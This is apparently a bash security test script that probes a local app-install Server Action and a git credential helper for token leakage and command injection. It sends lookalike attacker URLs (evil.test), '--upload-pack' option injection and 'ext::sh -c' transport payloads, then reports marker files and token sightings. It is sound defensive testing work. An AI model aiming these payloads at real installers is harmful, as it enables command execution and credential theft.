#!/usr/bin/env bash
# SF-03, SF-08, SF-14: URLs that try to make the install hand the token to someone
# else, sent to the real Server Action with the owner's session. Prints who received
# what, by sha. Also runs `git credential fill` against the helper the core ships.
set -uo pipefail
W=/var/tmp/crp
DB=aioson_play_online
HOST=play.127-0-0-1.sslip.io
SESSION=$W/qa-session.cookie
APPS=/opt/aioson/play-online/apps
TOKEN=gho_qa_owner-1
OWNER_SHA=$(printf '%s' "$TOKEN" | sha256sum | cut -c1-12)
ACTION=$(node "$W/action-ids.mjs" | node -e "let s='';process.stdin.on('data',d=>s+=d).on('end',()=>console.log(JSON.parse(s).installFromGitHub.id))")
echo "active token sha: $OWNER_SHA"

attempt() {
  local label=$1 url=$2 branch=$3 slug=$4
  local mark; mark=$(wc -l < "$W/fake.log")
  local body; body=$(node -e 'console.log(JSON.stringify([{repoUrl:process.argv[1],branch:process.argv[2],slug:process.argv[3]}]))' -- "$url" "$branch" "$slug")
  local reply; reply=$(curl -sk --resolve "$HOST:443:127.0.0.1" -b "$SESSION" -H "Next-Action: $ACTION" -H 'Content-Type: text/plain;charset=UTF-8' -H 'Accept: text/x-component' --data-binary "$body" "https://$HOST/repository")
  local leaked=no; printf '%s' "$reply" | grep -qF "$TOKEN" && leaked=YES
  local summary; summary=$(printf '%s' "$reply" | grep -oE '"ok":(true|false)|"errorMessage":"[^"]{0,110}' | tr '\n' ' ')
  local seen; seen=$(tail -n +"$((mark+1))" "$W/fake.log" | grep -E '"path":"' | node -e "
    let s='';process.stdin.on('data',d=>s+=d).on('end',()=>{
      const c={};
      for (const l of s.trim().split('\n').filter(Boolean)) {
        const j=JSON.parse(l);
        const a=j.auth==='none'?'none':(j.auth.user??j.auth.scheme)+':'+j.auth.secretSha;
        const k=j.host+' '+a; c[k]=(c[k]||0)+1;
      }
      console.log(JSON.stringify(c));
    })")
  echo "[$label] $summary"
  echo "    token in reply: $leaked | fake saw: $seen | dir left: $([ -d "$APPS/$slug" ] && echo yes || echo no) | row: $(mysql -N -B -e "select count(*) from $DB.apps where slug='$slug'")"
  rm -rf "${APPS:?}/$slug"
}

attempt 'other host' 'https://evil.test/acme/crp-probe.git' main crp-h-evil
attempt 'userinfo lookalike' 'https://github.com@evil.test/acme/crp-probe.git' main crp-h-at
attempt 'backslash lookalike' 'https://github.com\@evil.test/acme/crp-probe.git' main crp-h-back
attempt 'subdomain lookalike' 'https://github.com.evil.test/acme/crp-probe.git' main crp-h-sub
attempt 'http downgrade' 'http://github.com/acme/crp-probe.git' main crp-h-http
attempt 'option in the url' '--upload-pack=/tmp/qa-pwn' main crp-h-opt
attempt 'option in the branch' 'https://github.com/acme/crp-probe.git' '--upload-pack=/tmp/qa-pwn' crp-h-optb
attempt 'ext transport' 'ext::sh -c touch% /tmp/qa-pwn-ext' main crp-h-ext
attempt 'ext transport, no space' 'ext::/bin/touch%20/tmp/qa-pwn-ext' main crp-h-ext2
attempt 'file transport' "file://$W/git/acme/crp-probe.git" nonexistent crp-h-file
echo "command-execution marker files: $(ls /tmp/qa-pwn* 2>/dev/null | wc -l)"

echo; echo '--- the helper the core ships, through real `git credential fill`'
cat > "$W/qa-credential-fill.mjs" <<'NODE'
import { execFileSync } from 'node:child_process';
const { GITHUB_CREDENTIAL_ARGS, GIT_TOKEN_ENV } = await import('/opt/aioson/play-online-src/apps/core/dist/lifecycle/runners/git-source-provider.js');
const marker = 'qa-synthetic-helper-value';
for (const url of ['https://github.com/acme/x.git', 'https://GITHUB.com/acme/x.git', 'https://github.com:443/acme/x.git', 'https://evil.test/x.git', 'https://github.com.evil.test/x.git', 'https://evil.test/github.com/x.git', 'https://github.com:8443/x.git', 'http://github.com/x.git', 'https://sub.github.com/x.git', 'https://api.github.com/x.git']) {
  let answer;
  try {
    const out = execFileSync('git', [...GITHUB_CREDENTIAL_ARGS, 'credential', 'fill'], {
      input: `url=${url}\n\n`,
      env: { PATH: process.env.PATH, [GIT_TOKEN_ENV]: marker, GIT_TERMINAL_PROMPT: '0', GIT_ASKPASS: '', SSH_ASKPASS: '' },
      stdio: ['pipe', 'pipe', 'pipe'],
    }).toString();
    answer = out.includes(marker) ? 'ANSWERED' : 'silent';
  } catch {
    answer = 'silent';
  }
  console.log(`${answer.padEnd(9)} ${url}`);
}
NODE
node "$W/qa-credential-fill.mjs"
